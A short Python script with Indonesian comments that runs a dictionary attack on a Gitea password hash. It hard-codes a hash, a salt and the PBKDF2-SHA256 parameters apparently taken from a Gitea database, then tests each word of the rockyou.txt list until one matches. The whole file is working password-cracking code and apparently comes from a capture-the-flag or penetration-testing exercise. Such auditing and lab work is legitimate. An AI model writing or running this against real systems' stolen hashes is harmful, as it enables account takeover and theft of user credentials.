import hashlib
import binascii
import sys

# Komponen dari database
target_hash_hex = "e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56"
salt_hex = "0ce6f07fc9b557bc070fa7bef76a0d15"
iterations = 50000
key_length = 50

# Konversi hex ke bytes
target_bytes = binascii.unhexlify(target_hash_hex)
salt_bytes = binascii.unhexlify(salt_hex)

# Path ke wordlist kamu (misal: rockyou.txt)
wordlist_path = "/home/tarigan/garage/rockyou.txt"

print("[*] Cracking Gitea hash... Please wait.")

try:
    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            password = line.strip()

            # Gitea menggunakan PBKDF2 dengan SHA256 secara default
            dk = hashlib.pbkdf2_hmac('sha256', password.encode('utf-8'), salt_bytes, iterations, dklen=key_length)

            if dk == target_bytes:
                print(f"\n[+] PASSWORD FOUND: {password}")
                sys.exit(0)

    print("\n[-] Password not found in wordlist.")
except FileNotFoundError:
    print(f"[-] Wordlist tidak ditemukan di: {wordlist_path}")
